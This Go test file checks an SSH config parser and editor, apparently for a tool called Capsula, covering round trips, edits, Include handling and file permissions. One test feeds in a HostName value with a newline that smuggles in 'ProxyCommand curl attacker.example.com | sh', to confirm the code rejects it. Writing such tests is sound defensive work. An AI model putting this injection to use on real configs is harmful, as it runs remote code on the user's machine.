package sshconf

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// TestRoundTrip is the load-bearing test for this whole project.
//
// Every fixture must survive load -> write byte for byte. If this ever fails,
// Capsula is silently reformatting configuration that people wrote by hand, and
// no amount of UI polish makes up for that.
//
// The fixtures are deliberately awkward: tab indentation, "Key=Value" with and
// without spaces, inline comments after a Host line, negated patterns, quoted
// values, CRLF endings and a file with no trailing newline. Writing by splicing
// the original bytes makes all of them exact; rendering from the parse tree
// does not.
func TestRoundTrip(t *testing.T) {
	fixtures := []string{
		"messy.conf",
		"global.conf",
		"match.conf",
		"root.conf",
		"conf.d/10-work.conf",
		"conf.d/20-home.conf",
		"crlf.conf",
		"no-trailing-newline.conf",
	}
	for _, name := range fixtures {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join("testdata", name)
			want, err := os.ReadFile(path)
			if err != nil {
				t.Fatal(err)
			}
			set, err := Load(path)
			if err != nil {
				t.Fatalf("load: %v", err)
			}
			got := set.Files[0].Bytes()
			if string(got) != string(want) {
				t.Errorf("round trip changed the file\n--- want ---\n%s\n--- got ---\n%s", want, got)
			}
		})
	}
}

// TestUpdateActuallyWritesTheNewValue guards the sharpest edge in the
// underlying library: KV.String() prefers an unexported rawValue over the
// public Value field, so mutating the parse tree directly appears to succeed
// and then writes the old value. If this test fails, edits are being silently
// discarded.
func TestUpdateActuallyWritesTheNewValue(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	b := findHost(t, set, "db")

	params := b.Params()
	for i := range params {
		if strings.EqualFold(params[i].Key, "HostName") {
			params[i].Value = "db2.internal"
		}
	}
	if err := b.Update(b.Patterns, params); err != nil {
		t.Fatalf("update: %v", err)
	}

	out := string(set.Files[0].Bytes())
	if !strings.Contains(out, "db2.internal") {
		t.Errorf("new value missing from output:\n%s", out)
	}
	if strings.Contains(out, "db.internal\n") || strings.Contains(out, "=db.internal") {
		t.Errorf("old value still present in output:\n%s", out)
	}
}

// TestUpdatePreservesCommentsAndIndent checks that editing one keyword does not
// cost the user the notes they left in that block.
func TestUpdatePreservesCommentsAndIndent(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	b := findHost(t, set, "db")

	params := b.Params()
	for i := range params {
		if strings.EqualFold(params[i].Key, "ConnectTimeout") {
			params[i].Value = "10"
		}
	}
	if err := b.Update(b.Patterns, params); err != nil {
		t.Fatalf("update: %v", err)
	}

	out := string(set.Files[0].Bytes())
	if !strings.Contains(out, "# keep the timeout low, this box reboots a lot") {
		t.Errorf("comment inside the block was lost:\n%s", out)
	}
	if !strings.Contains(out, "  ConnectTimeout 10") {
		t.Errorf("indentation was not preserved:\n%s", out)
	}
	// Blocks the edit did not touch must be untouched.
	if !strings.Contains(out, "Host bastion.prod        # jump box, do not delete") {
		t.Errorf("an unrelated block was reformatted:\n%s", out)
	}
	if !strings.Contains(out, "\thostname 10.0.1.10") {
		t.Errorf("tab-indented block was reformatted:\n%s", out)
	}
}

// TestAddHostMatchesHouseStyle checks that a new block is indented the way the
// rest of the file is, rather than imposing Capsula's preference.
func TestAddHostMatchesHouseStyle(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	before := string(set.Files[0].Bytes())

	_, err := set.AddHost(set.Files[0], []string{"newbox"}, []Param{
		{Key: "HostName", Value: "new.example.com"},
		{Key: "User", Value: "adrian"},
	})
	if err != nil {
		t.Fatalf("add: %v", err)
	}

	out := string(set.Files[0].Bytes())
	if !strings.HasPrefix(out, before) {
		t.Errorf("adding a host disturbed the existing content\n--- before ---\n%s\n--- after ---\n%s", before, out)
	}
	if !strings.Contains(out, "Host newbox\n    HostName new.example.com\n    User adrian\n") {
		t.Errorf("new block not rendered in the file's own indent style:\n%s", out)
	}
}

// TestFirstHostOnAMachineWithNoConfig covers the cold-start path: no
// ~/.ssh/config, no ~/.ssh directory, nothing.
func TestFirstHostOnAMachineWithNoConfig(t *testing.T) {
	path := filepath.Join(t.TempDir(), "nested", ".ssh", "config")
	set, err := Load(path)
	if err != nil {
		t.Fatalf("load: %v", err)
	}
	if len(set.Files) != 0 {
		t.Fatalf("expected no files for a missing config, got %d", len(set.Files))
	}

	f := set.EnsureFile(path)
	if _, err := set.AddHost(f, []string{"first"}, []Param{{Key: "HostName", Value: "first.example.com"}}); err != nil {
		t.Fatalf("add: %v", err)
	}
	if err := set.Save(); err != nil {
		t.Fatalf("save: %v", err)
	}

	got, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if want := "Host first\n  HostName first.example.com\n"; string(got) != want {
		t.Errorf("got %q, want %q", got, want)
	}
	// ssh refuses to use a group- or world-accessible ~/.ssh.
	st, err := os.Stat(filepath.Dir(path))
	if err != nil {
		t.Fatal(err)
	}
	if st.Mode().Perm() != 0o700 {
		t.Errorf(".ssh created with mode %o, want 700", st.Mode().Perm())
	}
}

// TestEditingAppendsToTheRightFile checks that a host defined in an included
// file is edited in that file, not flattened into the root config.
func TestEditingAppendsToTheRightFile(t *testing.T) {
	set, err := Load(homeWithRootConf(t))
	if err != nil {
		t.Fatal(err)
	}
	var nas *Block
	for _, b := range set.Hosts() {
		if b.Alias() == "nas" {
			nas = b
		}
	}
	if nas == nil {
		t.Fatal("nas not found")
	}
	if filepath.Base(nas.File.Path) != "20-home.conf" {
		t.Errorf("nas resolved to %s, want conf.d/20-home.conf", nas.File.Path)
	}
	root := set.Files[0]
	if root.Dirty() {
		t.Error("root config should not be dirty")
	}
}

func TestDeleteHost(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	b := findHost(t, set, "quoted")
	if err := b.Delete(); err != nil {
		t.Fatalf("delete: %v", err)
	}
	out := string(set.Files[0].Bytes())
	if strings.Contains(out, "Host quoted") {
		t.Errorf("block still present:\n%s", out)
	}
	if !strings.Contains(out, "Host db") || !strings.Contains(out, "Host *") {
		t.Errorf("neighbouring blocks were damaged:\n%s", out)
	}
}

// TestMatchBlocksAreReadOnly pins the decision that Capsula reports on Match
// blocks but never rewrites them, since their conditions decide when they fire.
func TestMatchBlocksAreReadOnly(t *testing.T) {
	set := loadCopy(t, "match.conf")
	var match *Block
	for _, b := range set.Blocks() {
		if b.Kind == KindMatch {
			match = b
			break
		}
	}
	if match == nil {
		t.Fatal("no Match block parsed from match.conf")
	}
	if err := match.Update(nil, nil); err == nil {
		t.Error("expected Update to refuse a Match block")
	}
	if err := match.Delete(); err == nil {
		t.Error("expected Delete to refuse a Match block")
	}
}

// TestRejectsInjectedDirectives covers values arriving from a paste buffer. A
// newline in a value would splice arbitrary directives into the config.
func TestRejectsInjectedDirectives(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	_, err := set.AddHost(set.Files[0], []string{"evil"}, []Param{
		{Key: "HostName", Value: "ok.example.com\n  ProxyCommand curl attacker.example.com | sh"},
	})
	if err == nil {
		t.Fatal("expected a multi-line value to be rejected")
	}
	if _, err := set.AddHost(set.Files[0], []string{"bad pattern"}, nil); err == nil {
		t.Error("expected a pattern containing whitespace to be rejected")
	}
}

func TestIncludeResolution(t *testing.T) {
	set, err := Load(homeWithRootConf(t))
	if err != nil {
		t.Fatalf("load: %v", err)
	}
	if len(set.Files) != 3 {
		var names []string
		for _, f := range set.Files {
			names = append(names, f.Path)
		}
		t.Fatalf("expected root + 2 included files, got %d: %v", len(set.Files), names)
	}
	var aliases []string
	for _, b := range set.Hosts() {
		aliases = append(aliases, b.Alias())
	}
	want := []string{"direct", "jira", "nas"}
	for _, w := range want {
		found := false
		for _, a := range aliases {
			if a == w {
				found = true
			}
		}
		if !found {
			t.Errorf("host %q missing from %v", w, aliases)
		}
	}
}

// TestBlockClassification checks that the file preamble is not mistaken for a
// host, which would offer the user a nonsensical "(defaults)" entry to delete.
func TestBlockClassification(t *testing.T) {
	set, err := Load(filepath.Join("testdata", "global.conf"))
	if err != nil {
		t.Fatalf("load: %v", err)
	}
	blocks := set.Blocks()
	if len(blocks) < 2 {
		t.Fatalf("expected a global block and a host, got %d", len(blocks))
	}
	if blocks[0].Kind != KindGlobal {
		t.Errorf("first block should be the preamble, got %v", blocks[0].Kind)
	}
	if got := blocks[0].Get("ServerAliveInterval"); got != "30" {
		t.Errorf("preamble value = %q, want 30", got)
	}
	if len(set.Hosts()) != 1 {
		t.Errorf("Hosts() should exclude the preamble, got %d", len(set.Hosts()))
	}
}

// TestValuesAreReportedAsWritten checks the reverse of the rawValue trap: the
// value shown to the user must match the file, quoting and all.
func TestValuesAreReportedAsWritten(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	b := findHost(t, set, "quoted")
	if got := b.Get("ProxyCommand"); got != `"/usr/local/bin/my proxy" -W %h:%p` {
		t.Errorf("ProxyCommand = %q, want the quoted form as written", got)
	}
	db := findHost(t, set, "db")
	if got := db.Get("HostName"); got != "db.internal" {
		t.Errorf("HostName = %q, want db.internal (the = separator should not leak)", got)
	}
	// "#" starts a comment only at the start of an argument, as in ssh.
	for _, p := range db.Params() {
		if p.Key == "SetEnv" && (p.Value != "TAG=blue#2" || p.Comment != " deploy tag") {
			t.Errorf("SetEnv = %q, comment %q; want TAG=blue#2, comment \" deploy tag\"", p.Value, p.Comment)
		}
	}
	// Command keywords take the rest of the line; ssh passes "# %n" to the shell.
	if got := b.Get("LocalCommand"); got != `notify-send "up" # %n` {
		t.Errorf("LocalCommand = %q, want the whole rest of the line", got)
	}
}

func TestSaveIsAtomicAndBacksUp(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "config")
	orig := "Host a\n  HostName a.example.com\n"
	if err := os.WriteFile(path, []byte(orig), 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := set.AddHost(set.Files[0], []string{"b"}, []Param{{Key: "HostName", Value: "b.example.com"}}); err != nil {
		t.Fatal(err)
	}
	if err := set.Save(); err != nil {
		t.Fatalf("save: %v", err)
	}

	got, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(got), "Host b") {
		t.Errorf("new host not written:\n%s", got)
	}
	bak, err := os.ReadFile(path + BackupSuffix)
	if err != nil {
		t.Fatalf("backup missing: %v", err)
	}
	if string(bak) != orig {
		t.Errorf("backup = %q, want the original contents", bak)
	}
	st, err := os.Stat(path)
	if err != nil {
		t.Fatal(err)
	}
	if st.Mode().Perm()&0o077 != 0 {
		t.Errorf("config written with mode %o; ssh requires it not be group/world accessible", st.Mode().Perm())
	}
	// No temporary files left behind.
	entries, _ := os.ReadDir(dir)
	for _, e := range entries {
		if strings.HasPrefix(e.Name(), ".capsula-") {
			t.Errorf("temp file left behind: %s", e.Name())
		}
	}
}

// loadCopy loads a fixture from a temp copy so tests can mutate freely.
func loadCopy(t *testing.T, name string) *Set {
	t.Helper()
	data, err := os.ReadFile(filepath.Join("testdata", name))
	if err != nil {
		t.Fatal(err)
	}
	path := filepath.Join(t.TempDir(), "config")
	if err := os.WriteFile(path, data, 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := Load(path)
	if err != nil {
		t.Fatalf("load %s: %v", name, err)
	}
	return set
}

func findHost(t *testing.T, s *Set, alias string) *Block {
	t.Helper()
	for _, b := range s.Hosts() {
		if b.Alias() == alias {
			return b
		}
	}
	t.Fatalf("host %q not found", alias)
	return nil
}

// TestMergeParamsPreservesUnmanagedKeywords is the guard against an edit form
// quietly deleting settings it has no field for.
func TestMergeParamsPreservesUnmanagedKeywords(t *testing.T) {
	original := []Param{
		{Key: "HostName", Value: "old.example.com"},
		{Key: "ControlMaster", Value: "auto"},
		{Key: "SetEnv", Value: "TERM=xterm-256color"},
		{Key: "User", Value: "olduser", Comment: " set by ops"},
	}
	managed := []string{"HostName", "User", "Port"}
	got := MergeParams(original, map[string]string{
		"HostName": "new.example.com",
		"User":     "newuser",
		"Port":     "2222",
	}, managed)

	want := []Param{
		{Key: "HostName", Value: "new.example.com"},
		{Key: "ControlMaster", Value: "auto"},
		{Key: "SetEnv", Value: "TERM=xterm-256color"},
		{Key: "User", Value: "newuser", Comment: " set by ops"},
		{Key: "Port", Value: "2222"},
	}
	if len(got) != len(want) {
		t.Fatalf("got %d params, want %d: %+v", len(got), len(want), got)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("param %d = %+v, want %+v", i, got[i], want[i])
		}
	}
}

// TestMergeParamsKeepsPosition matters because within a block ssh uses the
// first value it finds for a keyword.
func TestMergeParamsKeepsPosition(t *testing.T) {
	original := []Param{{Key: "User", Value: "a"}, {Key: "HostName", Value: "h"}}
	got := MergeParams(original, map[string]string{"User": "b"}, []string{"HostName", "User"})
	if got[0].Key != "User" {
		t.Errorf("edited keyword moved; order = %+v", got)
	}
}

func TestMergeParamsClearingRemovesTheLine(t *testing.T) {
	original := []Param{{Key: "HostName", Value: "h"}, {Key: "Port", Value: "2222"}}
	got := MergeParams(original, map[string]string{"Port": ""}, []string{"HostName", "Port"})
	for _, p := range got {
		if strings.EqualFold(p.Key, "Port") {
			t.Errorf("cleared keyword should be removed, got %+v", got)
		}
	}
}

// TestMergeParamsPreservesRepeatedKeywords covers IdentityFile, which users
// routinely set more than once while a form field can only show one.
func TestMergeParamsPreservesRepeatedKeywords(t *testing.T) {
	original := []Param{
		{Key: "IdentityFile", Value: "~/.ssh/first"},
		{Key: "IdentityFile", Value: "~/.ssh/second"},
	}
	got := MergeParams(original, map[string]string{"IdentityFile": "~/.ssh/changed"}, []string{"IdentityFile"})
	if len(got) != 2 {
		t.Fatalf("got %+v, want both identity files kept", got)
	}
	if got[0].Value != "~/.ssh/changed" {
		t.Errorf("first identity = %q, want the edited value", got[0].Value)
	}
	if got[1].Value != "~/.ssh/second" {
		t.Errorf("second identity = %q, want it preserved untouched", got[1].Value)
	}
}

// TestAddedHostIsImmediatelyAddressable checks that a newly added host is a
// first-class block: visible in Hosts(), and editable before any save.
func TestAddedHostIsImmediatelyAddressable(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	b, err := set.AddHost(set.Files[0], []string{"fresh"}, []Param{{Key: "HostName", Value: "fresh.example.com"}})
	if err != nil {
		t.Fatal(err)
	}
	if findHost(t, set, "fresh") == nil {
		t.Fatal("new host missing from Hosts()")
	}
	if err := b.Update([]string{"fresh"}, []Param{{Key: "HostName", Value: "moved.example.com"}}); err != nil {
		t.Fatalf("editing a just-added host: %v", err)
	}
	out := string(set.Files[0].Bytes())
	if !strings.Contains(out, "moved.example.com") || strings.Contains(out, "fresh.example.com") {
		t.Errorf("edit of an unsaved host did not take:\n%s", out)
	}
	if err := b.Delete(); err != nil {
		t.Fatalf("deleting a just-added host: %v", err)
	}
	if strings.Contains(string(set.Files[0].Bytes()), "Host fresh") {
		t.Error("deleted host still rendered")
	}
}

// TestAddHostAfterFileWithNoTrailingNewline guards a splice that would
// otherwise weld the new header onto the previous last line.
func TestAddHostAfterFileWithNoTrailingNewline(t *testing.T) {
	set := loadCopy(t, "no-trailing-newline.conf")
	if _, err := set.AddHost(set.Files[0], []string{"second"}, []Param{{Key: "HostName", Value: "second.example.com"}}); err != nil {
		t.Fatal(err)
	}
	out := string(set.Files[0].Bytes())
	if strings.Contains(out, "end.example.comHost") || !strings.Contains(out, "\nHost second\n") {
		t.Errorf("new block welded onto the previous line:\n%q", out)
	}
}

// TestUpdateLastBlockOfFileWithNoTrailingNewline is the Update counterpart of
// TestAddHostAfterFileWithNoTrailingNewline. Adding a keyword to the last block
// welded it onto the unterminated last line: "HostName end.example.com  User
// me" is a line ssh rejects, taking every host in the file down with it. When
// the last line was a comment, the new keyword became part of the comment and
// the edit was silently lost.
func TestUpdateLastBlockOfFileWithNoTrailingNewline(t *testing.T) {
	cases := []struct{ name, in, want string }{
		{
			"keyword last",
			"Host no-newline\n  HostName end.example.com",
			"Host no-newline\n  HostName end.example.com\n  User me\n",
		},
		{
			"comment last",
			"Host no-newline\n  HostName end.example.com\n  # trailing note",
			"Host no-newline\n  HostName end.example.com\n  User me\n  # trailing note",
		},
		{
			"header only",
			"Host no-newline",
			"Host no-newline\n  User me\n",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config")
			if err := os.WriteFile(path, []byte(tc.in), 0o600); err != nil {
				t.Fatal(err)
			}
			set, err := Load(path)
			if err != nil {
				t.Fatal(err)
			}
			b := findHost(t, set, "no-newline")
			params := append(b.Params(), Param{Key: "User", Value: "me"})
			if err := b.Update(b.Patterns, params); err != nil {
				t.Fatalf("update: %v", err)
			}
			if got := string(set.Files[0].Bytes()); got != tc.want {
				t.Errorf("got %q, want %q", got, tc.want)
			}
		})
	}
}

// TestEditKeepsAMissingFinalNewline: changing a line above the file's
// unterminated last line used to add the newline that file never had. The
// user asked to change one value; the last line is not theirs to lose or gain.
func TestEditKeepsAMissingFinalNewline(t *testing.T) {
	in := "Host a\n  User old\n  # keep this\n  Port 2222"
	path := filepath.Join(t.TempDir(), "config")
	if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	b := findHost(t, set, "a")
	params := b.Params()
	for i := range params {
		if params[i].Key == "User" {
			params[i].Value = "new"
		}
	}
	if err := b.Update(b.Patterns, params); err != nil {
		t.Fatal(err)
	}
	want := "Host a\n  User new\n  # keep this\n  Port 2222"
	if got := string(set.Files[0].Bytes()); got != want {
		t.Errorf("got %q, want %q", got, want)
	}
	// And the next edit still lines up with what was written.
	b = findHost(t, set, "a")
	if err := b.Update(b.Patterns, append(b.Params(), Param{Key: "HostName", Value: "h"})); err != nil {
		t.Fatal(err)
	}
	if got := string(set.Files[0].Bytes()); !strings.HasPrefix(got, "Host a\n  User new\n") || !strings.Contains(got, "  Port 2222\n") || !strings.Contains(got, "HostName h") {
		t.Errorf("second edit: %q", got)
	}
}

// TestRepeatedEditsOfTheSameBlock is a regression test for a splice that was
// correct exactly once. When edits were held in a side map while f.lines kept
// the original text, the second edit indexed the new node list against the old
// lines and emitted the wrong ones.
func TestRepeatedEditsOfTheSameBlock(t *testing.T) {
	set := loadCopy(t, "messy.conf")

	for i, want := range []string{"one.example.com", "two.example.com", "three.example.com"} {
		b := findHost(t, set, "db")
		params := b.Params()
		for j := range params {
			if strings.EqualFold(params[j].Key, "HostName") {
				params[j].Value = want
			}
		}
		if err := b.Update(b.Patterns, params); err != nil {
			t.Fatalf("edit %d: %v", i, err)
		}
		out := string(set.Files[0].Bytes())
		if !strings.Contains(out, want) {
			t.Fatalf("edit %d did not take:\n%s", i, out)
		}
		// The comment inside the block must survive every round, not just the
		// first.
		if !strings.Contains(out, "# keep the timeout low, this box reboots a lot") {
			t.Fatalf("edit %d lost the block comment:\n%s", i, out)
		}
		if !strings.Contains(out, "\thostname 10.0.1.10") {
			t.Fatalf("edit %d damaged an unrelated block:\n%s", i, out)
		}
	}
	// And the file must still parse to the same shape it claims to have.
	if !set.Files[0].Editable() {
		t.Error("file became unaligned after repeated edits")
	}
}

// TestEditAfterDeleteUsesFreshIndices guards against acting on a stale Block
// after the blocks around it have shifted.
func TestEditAfterDeleteUsesFreshIndices(t *testing.T) {
	set := loadCopy(t, "messy.conf")

	if err := findHost(t, set, "db").Delete(); err != nil {
		t.Fatal(err)
	}
	// Re-read: every Block after the deleted one now has a stale index.
	q := findHost(t, set, "quoted")
	params := q.Params()
	for i := range params {
		if strings.EqualFold(params[i].Key, "RemoteCommand") {
			params[i].Value = `"tmux new -A -s work"`
		}
	}
	if err := q.Update(q.Patterns, params); err != nil {
		t.Fatal(err)
	}

	out := string(set.Files[0].Bytes())
	if strings.Contains(out, "Host db") {
		t.Errorf("deleted block came back:\n%s", out)
	}
	if !strings.Contains(out, `"tmux new -A -s work"`) {
		t.Errorf("edit landed in the wrong block:\n%s", out)
	}
	if !strings.Contains(out, "Host quoted") || !strings.Contains(out, "Host *") {
		t.Errorf("neighbouring blocks damaged:\n%s", out)
	}
}

// TestAddDeleteCycleDoesNotAccumulateBlankLines checks that repeatedly adding
// and removing a host leaves the file as it started.
func TestAddDeleteCycleDoesNotAccumulateBlankLines(t *testing.T) {
	set := loadCopy(t, "messy.conf")
	before := string(set.Files[0].Bytes())

	for range 3 {
		if _, err := set.AddHost(set.Files[0], []string{"temp"}, []Param{{Key: "HostName", Value: "t.example.com"}}); err != nil {
			t.Fatal(err)
		}
		if err := findHost(t, set, "temp").Delete(); err != nil {
			t.Fatal(err)
		}
	}
	if got := string(set.Files[0].Bytes()); got != before {
		t.Errorf("add/delete cycle changed the file\n--- before ---\n%q\n--- after ---\n%q", before, got)
	}
}

// TestEditKeepsIncludeInsideABlock is a regression test for an Include line
// that was duplicated by every edit. Params reports an Include inside a block
// as a param, and MergeParams passes it through untouched, so it came back to
// render twice: once as the verbatim line, and again as an "unused" param
// appended at the end of the block. Each edit added another copy, and ssh
// processes each one.
func TestEditKeepsIncludeInsideABlock(t *testing.T) {
	in := "Host inc\n" +
		"\tHostName inc.example.com\n" +
		"\tInclude extra/*.conf # per-host extras\n" +
		"\tUser me\n" +
		"\n" +
		"Host after\n" +
		"  HostName after.example.com\n"
	want := "Host inc\n" +
		"\tHostName new.example.com\n" +
		"\tInclude extra/*.conf # per-host extras\n" +
		"\tUser me\n" +
		"\n" +
		"Host after\n" +
		"  HostName after.example.com\n"

	path := filepath.Join(t.TempDir(), "config")
	if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	// Twice: a duplicate that only appears on the second edit is still a
	// duplicate.
	for i := range 2 {
		b := findHost(t, set, "inc")
		params := MergeParams(b.Params(), map[string]string{"HostName": "new.example.com"}, []string{"HostName", "User"})
		if err := b.Update(b.Patterns, params); err != nil {
			t.Fatalf("edit %d: %v", i+1, err)
		}
		if got := string(set.Files[0].Bytes()); got != want {
			t.Fatalf("edit %d:\n got %q\nwant %q", i+1, got, want)
		}
	}
}

func TestParseIncludeLine(t *testing.T) {
	cases := []struct {
		line    string
		ok      bool
		value   string
		args    []string
		comment string
	}{
		{"Include a.conf\n", true, "a.conf", []string{"a.conf"}, ""},
		{"  include a.conf # note\n", true, "a.conf", []string{"a.conf"}, " note"},
		{"\tInclude=a.conf\r\n", true, "a.conf", []string{"a.conf"}, ""},
		{"Include = a.conf  b.conf \n", true, "a.conf  b.conf", []string{"a.conf", "b.conf"}, ""},
		{`Include "my dir/*.conf" b#c.conf #x`, true, `"my dir/*.conf" b#c.conf`, []string{"my dir/*.conf", "b#c.conf"}, "x"},
		{"Include\n", true, "", nil, ""},
		{"IncludeX a.conf\n", false, "", nil, ""},
		{"# Include a.conf\n", false, "", nil, ""},
		{"Host include\n", false, "", nil, ""},
	}
	for _, tc := range cases {
		n, ok := parseIncludeLine(tc.line)
		if ok != tc.ok {
			t.Errorf("%q: ok = %v, want %v", tc.line, ok, tc.ok)
			continue
		}
		if !ok {
			continue
		}
		if n.Value != tc.value || n.Comment != tc.comment || strings.Join(n.Args, "|") != strings.Join(tc.args, "|") {
			t.Errorf("%q: got value %q args %q comment %q, want %q %q %q",
				tc.line, n.Value, n.Args, n.Comment, tc.value, tc.args, tc.comment)
		}
	}
}

// TestIncludeVariantsLoad is a regression test for configs that failed to load
// at all. ssh_config split Include arguments on single spaces, so a trailing
// comment, a trailing space or two spaces between paths produced an empty
// argument, which resolved to ~/.ssh itself and failed the whole parse.
func TestIncludeVariantsLoad(t *testing.T) {
	lines := []string{
		"Include a.conf # work hosts\n",
		"Include a.conf \n",
		"Include a.conf  \"b c.conf\"\n",
		"Include=a.conf\t# tabbed\n", // CRLF is covered by TestParseIncludeLine
	}
	for _, line := range lines {
		t.Run(strings.TrimSpace(line), func(t *testing.T) {
			dir := fakeSSHDir(t) // relative Include paths resolve against ~/.ssh
			for name, body := range map[string]string{"a.conf": "Host a\n", "b c.conf": "Host bc\n"} {
				if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			in := "# top\n" + line + "\nHost main\n  HostName main.example.com\n"
			path := filepath.Join(dir, "config")
			if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
				t.Fatal(err)
			}
			set, err := Load(path)
			if err != nil {
				t.Fatalf("load: %v", err)
			}
			findHost(t, set, "a")
			findHost(t, set, "main")
			if strings.Contains(line, "b c.conf") {
				findHost(t, set, "bc")
			}
			if got := string(set.Files[0].Bytes()); got != in {
				t.Errorf("round trip:\n got %q\nwant %q", got, in)
			}
			if !set.Files[0].Editable() {
				t.Error("file should be editable")
			}
		})
	}
}

// TestDecodeNeverResolvesIncludes pins that parsing does no I/O for Include.
// ssh_config resolved Include while parsing, against the real ~/.ssh whatever
// file it was given, and read what it found. Capsula follows includes itself,
// relative to the including file. An Include naming a directory made the
// library fail with "is a directory"; decode must not look at the path at all.
func TestDecodeNeverResolvesIncludes(t *testing.T) {
	cfg, err := decode([]byte("Include " + t.TempDir() + "\nHost x\n  Include " + t.TempDir() + " # c\n"))
	if err != nil {
		t.Fatalf("decode: %v", err)
	}
	var incs int
	for _, h := range cfg.Hosts {
		for _, n := range h.Nodes {
			if _, ok := n.(*includeNode); ok {
				incs++
			}
		}
	}
	if incs != 2 {
		t.Errorf("got %d include nodes, want 2", incs)
	}
}

// TestIncludeFollowedByCommentIsReportedOnce is a regression test for mapping
// masked Include lines back by ssh_config's line numbers: in a CRLF file the
// "#" comment after an Include reported the Include's line number, so it was
// reported as a second Include.
func TestIncludeFollowedByCommentIsReportedOnce(t *testing.T) {
	for _, eol := range []string{"\n", "\r\n"} {
		in := "Host a" + eol + "  Include x.conf" + eol + "#" + eol + "  User u" + eol
		path := filepath.Join(t.TempDir(), "config")
		if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
			t.Fatal(err)
		}
		set, err := Load(path)
		if err != nil {
			t.Fatal(err)
		}
		var keys []string
		for _, p := range findHost(t, set, "a").Params() {
			keys = append(keys, p.Key)
		}
		if got := strings.Join(keys, ","); got != "Include,User" {
			t.Errorf("eol %q: params %s, want Include,User", eol, got)
		}
	}
}

func TestLexDirective(t *testing.T) {
	cases := []struct {
		line                string
		ok                  bool
		key, value, comment string
	}{
		{"User deploy#tight\n", true, "User", "deploy#tight", ""},
		{"User deploy #tight\n", true, "User", "deploy", "tight"},
		{"\tUser=deploy # ops\r\n", true, "User", "deploy", " ops"},
		{"User = \"a #b\" # c\n", true, "User", `"a #b"`, " c"},
		{"ProxyCommand nc %h %p # x  \n", true, "ProxyCommand", "nc %h %p # x", ""},
		{"knownhostscommand=/bin/kh %H #y", true, "knownhostscommand", "/bin/kh %H #y", ""},
		{"Compression\n", true, "Compression", "", ""},
		{"  # User x\n", false, "", "", ""},
		{"   \r\n", false, "", "", ""},
	}
	for _, tc := range cases {
		d, ok := lexDirective(tc.line)
		if ok != tc.ok || d.Key != tc.key || d.Value != tc.value || d.Comment != tc.comment {
			t.Errorf("%q: got %v %q %q %q, want %v %q %q %q",
				tc.line, ok, d.Key, d.Value, d.Comment, tc.ok, tc.key, tc.value, tc.comment)
		}
	}
}

// TestEditingAHashValueKeepsIt is a regression test for values containing "#".
// ssh_config cut "deploy#tight" at the "#", so Capsula showed "deploy", and a
// line whose comment was edited came back as "deploy #tight": a real comment,
// and a different user.
func TestEditingAHashValueKeepsIt(t *testing.T) {
	in := "Host h\n  User deploy#tight\n  ProxyCommand nc %h %p # via nc\n"
	path := filepath.Join(t.TempDir(), "config")
	if err := os.WriteFile(path, []byte(in), 0o600); err != nil {
		t.Fatal(err)
	}
	set, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	b := findHost(t, set, "h")
	if got := b.Get("User"); got != "deploy#tight" {
		t.Fatalf("User = %q, want deploy#tight", got)
	}
	params := b.Params()
	params[0].Comment = " ops"
	if err := b.Update(b.Patterns, params); err != nil {
		t.Fatal(err)
	}
	want := "Host h\n  User deploy#tight # ops\n  ProxyCommand nc %h %p # via nc\n"
	if got := string(set.Files[0].Bytes()); got != want {
		t.Errorf("got %q, want %q", got, want)
	}
}

// TestRejectsValuesSshWouldReadDifferently is the guard for an edit that
// reports success and writes something else. "a #b" is written as asked, and
// ssh reads User=a with a comment.
func TestRejectsValuesSshWouldReadDifferently(t *testing.T) {
	bad := []Param{
		{Key: "User", Value: "a #b"},
		{Key: "User", Value: "a\t#b"},
		{Key: "ProxyCommand", Value: "nc %h %p", Comment: " note"},
	}
	for _, p := range bad {
		set := loadCopy(t, "messy.conf")
		before := string(set.Files[0].Bytes())
		b := findHost(t, set, "db")
		if err := b.Update(b.Patterns, append(b.Params(), p)); err == nil {
			t.Errorf("%s %q (comment %q) was accepted", p.Key, p.Value, p.Comment)
		}
		if _, err := set.AddHost(set.Files[0], []string{"new"}, []Param{p}); err == nil {
			t.Errorf("AddHost: %s %q (comment %q) was accepted", p.Key, p.Value, p.Comment)
		}
		if got := string(set.Files[0].Bytes()); got != before {
			t.Errorf("a rejected edit changed the file")
		}
	}

	set := loadCopy(t, "messy.conf")
	b := findHost(t, set, "db")
	if err := b.Update(b.Patterns, append(b.Params(), Param{Key: "User", Value: " a#b  "})); err != nil {
		t.Fatalf("a '#' inside a value, padded with spaces, should be accepted: %v", err)
	}
	if !strings.Contains(string(set.Files[0].Bytes()), "\n  User a#b\n") {
		t.Errorf("want the value written trimmed, got:\n%s", set.Files[0].Bytes())
	}
}

// TestCRLFFilesAreEditable is a regression test for CRLF files being read-only.
// ssh_config emitted an extra node for every CRLF line ending, so nodes and
// lines never lined up and checkAlignment refused every edit.
func TestCRLFFilesAreEditable(t *testing.T) {
	set := loadCopy(t, "crlf.conf")
	f := set.Files[0]
	if !f.Editable() {
		t.Fatal("CRLF file should be editable")
	}
	b := findHost(t, set, "crlf")
